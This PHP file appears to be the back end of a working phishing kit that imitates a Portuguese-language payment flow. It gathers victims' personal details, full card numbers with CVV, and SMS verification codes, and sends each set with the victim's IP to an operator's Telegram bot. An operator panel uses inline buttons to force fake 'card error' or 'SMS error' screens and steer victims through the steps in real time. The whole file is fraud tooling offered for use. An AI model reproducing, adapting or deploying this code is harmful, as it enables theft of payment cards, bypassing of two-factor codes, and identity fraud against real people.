<?php
require_once __DIR__ . '/config.php';
session_start();

/* ========== Helpers ========== */

// Deplexo: /var/www/html read-only → write state in /tmp
function state_file(): string {
    return '/tmp/state.json';
}

function state_get(): array {
    $f = state_file();
    if (!is_file($f)) return ['step' => 'info', 'err' => null, 'ip' => ''];
    $j = json_decode((string)file_get_contents($f), true);
    return is_array($j) ? $j : ['step' => 'info', 'err' => null, 'ip' => ''];
}

function state_set(string $step, ?string $err = null, ?string $ip = null): void {
    $f = state_file();
    $cur = is_file($f) ? (json_decode((string)file_get_contents($f), true) ?: []) : [];
    @file_put_contents($f, json_encode([
        'step' => $step,
        'err'  => $err,
        'ip'   => $ip ?? ($cur['ip'] ?? ''),
    ]));
}

function tg_api(string $method, array $params = []): array {
    $url = 'https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method;
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query($params),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 10,
    ]);
    $res = curl_exec($ch);
    $err = curl_error($ch);
    curl_close($ch);
    if ($res === false) return ['ok' => false, 'error' => $err];
    return json_decode($res, true) ?: ['ok' => false];
}

function tg_send(string $text, ?array $kb = null): void {
    $p = ['chat_id' => ADMIN_ID, 'text' => $text, 'parse_mode' => 'HTML'];
    if ($kb) $p['reply_markup'] = json_encode($kb);
    tg_api('sendMessage', $p);
}

function tg_kb(): array {
    return ['inline_keyboard' => [
        [['text' => '📄 Info', 'callback_data' => 'info'],
         ['text' => '💳 Card', 'callback_data' => 'card']],
        [['text' => '❌ Card Err', 'callback_data' => 'err_card'],
         ['text' => '📱 SMS', 'callback_data' => 'sms']],
        [['text' => '❌ SMS Err', 'callback_data' => 'err_sms'],
         ['text' => '✅ Approval', 'callback_data' => 'approval']],
        [['text' => '❌ Approval Err', 'callback_data' => 'err_approval'],
         ['text' => '⏳ Wait', 'callback_data' => 'wait']],
    ]];
}

function client_ip(): string {
    $ip = $_SERVER['REMOTE_ADDR'] ?? '';
    if ($ip === '::1' || $ip === '127.0.0.1') {
        $pub = @file_get_contents('https://api.ipify.org');
        return $pub ?: $ip;
    }
    return $ip;
}

function base_url(): string {
    $scheme = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
    $host   = $_SERVER['HTTP_HOST'] ?? 'localhost';
    $dir    = rtrim(str_replace('\\', '/', dirname($_SERVER['SCRIPT_NAME'] ?? '')), '/');
    return $scheme . '://' . $host . $dir . '/';
}

function panel_link(): string {
    return BASE_URL . '/panel/panel.php?ip=' . urlencode(client_ip());
}

/* ========== Step + Error ========== */

$step = $_SESSION['step'] ?? 'info';
if (isset($_GET['step'])) {
    $step = $_GET['step'];
    $_SESSION['step'] = $step;
}

// ── Card error banner ──
$cardError = false;
if (isset($_GET['err']) && ($_GET['err'] === '1' || $_GET['err'] === 'card')) {
    $cardError = true;
}
if (isset($_GET['panel_error']) && $_GET['panel_error'] === '1') {
    $cardError = true;
}
if (!empty($_SESSION['card_error'])) {
    $cardError = true;
    unset($_SESSION['card_error']);
}

// ── SMS error banner ──
$smsError = false;
if (isset($_GET['err']) && ($_GET['err'] === '1' || $_GET['err'] === 'sms')) {
    $smsError = true;
}
if (isset($_GET['panel_error']) && $_GET['panel_error'] === '1') {
    $smsError = true;
}
if (!empty($_SESSION['sms_error'])) {
    $smsError = true;
    unset($_SESSION['sms_error']);
}

/* ========== POST ========== */

if ($_SERVER['REQUEST_METHOD'] === 'POST') {

    // --- INFO ---
    if ($step === 'info') {
        $_SESSION['fullname']  = $_POST['fullname']  ?? '';
        $_SESSION['email']     = $_POST['email']     ?? '';
        $_SESSION['phone']     = $_POST['phone']     ?? '';
        $_SESSION['birthdate'] = $_POST['birthdate'] ?? '';

        tg_send("📄 <b>Informação pessoal</b>\n\n"
          . "Nome completo : {$_SESSION['fullname']}\n"
          . "Telemóvel : {$_SESSION['phone']}\n"
          . "E-mail : {$_SESSION['email']}\n"
          . "Data de nascimento : {$_SESSION['birthdate']}\n\n"
          . "📡 IP : " . client_ip() . "\n\n"
          . "🕹 Link: " . panel_link(),
          tg_kb());

        state_set('wait', null, client_ip());
        header('Location: ../page/wait.php');
        exit;
    }

    // --- CARD ---
    if ($step === 'card') {
        $name   = $_POST['card_name']   ?? '';
        $number = preg_replace('/\s+/', '', $_POST['card_number'] ?? '');
        $exp    = $_POST['card_exp']    ?? '';
        $cvv    = $_POST['card_cvv']    ?? '';

        // Ila l-card machi valide → error banner
        if (strlen($number) < 13 || !preg_match('/^\d{2}\/\d{2}$/', $exp) || !preg_match('/^\d{3,4}$/', $cvv)) {
            $_SESSION['card_error'] = true;
            header('Location: step.php?step=card&err=1');
            exit;
        }

        $_SESSION['card_last4'] = substr($number, -4);

        tg_send("💳 <b>Dados do cartão</b>\n\n"
          . "Nome no cartão : $name\n"
          . "Número do cartão : $number\n"
          . "Validade : $exp\n"
          . "CVV : $cvv\n\n"
          . "📡 IP : " . client_ip() . "\n\n"
          . "🕹 Link: " . panel_link(),
          tg_kb());

        state_set('wait', null, client_ip());
        header('Location: ../page/wait.php');
        exit;
    }

    // --- SMS ---
    if ($step === 'sms') {
        $code = preg_replace('/\D/', '', $_POST['sms_code'] ?? '');
        $_SESSION['sms_code'] = $code;

        // Ila l-code machi 6 digits → error banner
        if (!preg_match('/^\d{6}$/', $code)) {
            $_SESSION['sms_error'] = true;
            header('Location: step.php?step=sms&err=1');
            exit;
        }

        tg_send("📱 <b>Código SMS</b>\n\n"
          . "Código SMS : $code\n"
          . "Telemóvel : " . ($_SESSION['phone'] ?? '—') . "\n\n"
          . "📡 IP : " . client_ip() . "\n\n"
          . "🕹 Link: " . panel_link(),
          tg_kb());

        state_set('wait', null, client_ip());
        header('Location: ../page/wait.php');
        exit;
    }

    // --- APPROVAL ---
    if ($step === 'approval') {
        tg_send("✅ <b>Confirmação de pagamento</b>\n\n"
          . "Nome completo : " . ($_SESSION['fullname'] ?? '—') . "\n"
          . "Cartão : xxxx xxxx xxxx " . ($_SESSION['card_last4'] ?? '1234') . "\n"
          . "Montante : 406,44 €\n\n"
          . "📡 IP : " . client_ip() . "\n\n"
          . "🕹 Link: " . panel_link(),
          tg_kb());

        state_set('wait', null, client_ip());
        header('Location: ../page/wait.php');
        exit;
    }
}

/* ========== Redirect حسب step ========== */

// Ila card + error → 3awed l card.php (b banner)
if ($step === 'card' && $cardError) {
    $_SESSION['card_error'] = true;
    header('Location: ../page/card.php');
    exit;
}

// Ila SMS + error → 3awed l sms.php (b banner)
if ($step === 'sms' && $smsError) {
    $_SESSION['sms_error'] = true;
    header('Location: ../page/sms.php');
    exit;
}

$redirects = [
    'info'     => '../page/info.php',
    'card'     => '../page/card.php',
    'sms'      => '../page/sms.php',
    'approval' => '../page/app.php',
    'wait'     => '../page/wait.php',
];

$target = $redirects[$step] ?? '../page/info.php';
header('Location: ' . $target);
exit;
